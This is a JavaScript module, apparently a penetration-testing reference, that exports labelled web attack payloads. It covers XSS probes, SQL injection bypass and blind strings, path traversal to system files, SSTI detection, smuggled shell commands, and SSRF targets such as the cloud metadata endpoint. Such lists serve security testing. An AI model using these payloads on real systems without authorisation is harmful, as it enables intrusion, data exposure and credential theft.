'use strict';
/* Shared payload reference — AUTHORIZED TESTING ONLY. */
module.exports = {
  XSS: [
    ['<script>alert(1)</script>', 'classic reflected probe'],
    ['"><img src=x onerror=alert(1)>', 'attribute breakout via img'],
    ['<svg onload=alert(1)>', 'SVG event handler'],
    ['javascript:alert(1)', 'URI scheme (href/src sinks)'],
    ["'-alert(1)-'", 'JS string context breakout'],
  ],
  'SQL Injection': [
    ["' OR '1'='1", 'boolean auth-bypass probe'],
    ["' OR 1=1-- -", 'comment-terminated bypass'],
    ["admin'-- -", 'username comment-out'],
    ["' UNION SELECT NULL-- -", 'column count enumeration'],
    ["1 AND SLEEP(5)-- -", 'time-based blind (MySQL)'],
    ["'||pg_sleep(5)-- -", 'time-based blind (PostgreSQL)'],
  ],
  'Path Traversal / LFI': [
    ['../../../../etc/passwd', 'unix traversal'],
    ['..%2f..%2f..%2fetc%2fpasswd', 'URL-encoded traversal'],
    ['....//....//etc/passwd', 'filter-bypass doubling'],
    ['..\\..\\..\\windows\\win.ini', 'windows traversal'],
    ['php://filter/convert.base64-encode/resource=index.php', 'PHP wrapper source disclosure'],
  ],
  SSTI: [
    ['${7*7}', 'JSP/EL detection → 49'],
    ['{{7*7}}', 'Jinja2/Twig detection → 49'],
    ['#{7*7}', 'Ruby/Thymeleaf detection'],
    ['${{7*7}}', 'polyglot'],
  ],
  'Command Injection': [
    [';id', 'unix command chain'],
    ['| id', 'pipe to command'],
    ['`id`', 'backtick substitution'],
    ['$(id)', 'subshell substitution'],
    ['& whoami', 'windows chain'],
  ],
  'Open Redirect / SSRF': [
    ['//evil.example', 'protocol-relative redirect'],
    ['https://trusted@evil.example', 'userinfo confusion'],
    ['http://169.254.169.254/latest/meta-data/', 'cloud metadata (AWS IMDSv1)'],
    ['http://[::1]:80/', 'IPv6 loopback bypass'],
  ],
};
